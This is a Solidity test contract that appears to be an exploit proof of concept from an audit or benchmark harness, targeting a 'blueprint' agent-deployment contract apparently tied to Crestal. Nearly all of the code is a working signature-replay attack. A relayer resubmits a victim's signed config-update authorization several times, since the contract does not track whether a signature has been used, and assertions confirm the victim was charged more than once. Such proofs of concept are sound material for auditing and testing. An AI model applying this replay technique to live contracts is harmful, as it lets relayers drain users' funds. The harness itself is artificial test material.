// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L07_r2 is ExhibitHarness {
    uint256 constant N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1); // dust cost
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1); // dust cost
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address relayer = makeAddr("relayer");
        _victim(alice);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup(alice);

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";

        // Alice creates an agent via her signature (relayed)
        bytes32 d1 = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, d1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);
        vm.prank(relayer);
        bytes32 requestID =
            blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sig1);

        // worker picks up the deployment so config updates are allowed
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Alice signs an update-config authorization, relayer submits it once (legitimate)
        string memory cfg = "config-v1";
        bytes32 d2 = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, d2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig2);

        uint256 before = mockToken.balanceOf(alice);

        // Malicious relayer replays the SAME signature bytes repeatedly; no consumption tracking
        vm.prank(relayer);
        (bool ok1,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector,
                address(mockToken), pid, requestID, cfg, sig2
            )
        );
        vm.prank(relayer);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector,
                address(mockToken), pid, requestID, cfg, sig2
            )
        );

        uint256 drained = before - mockToken.balanceOf(alice);
        assertTrue(ok1 && ok2, "replays reverted");
        assertGt(drained, 1, "alice not double-charged");
    }
}

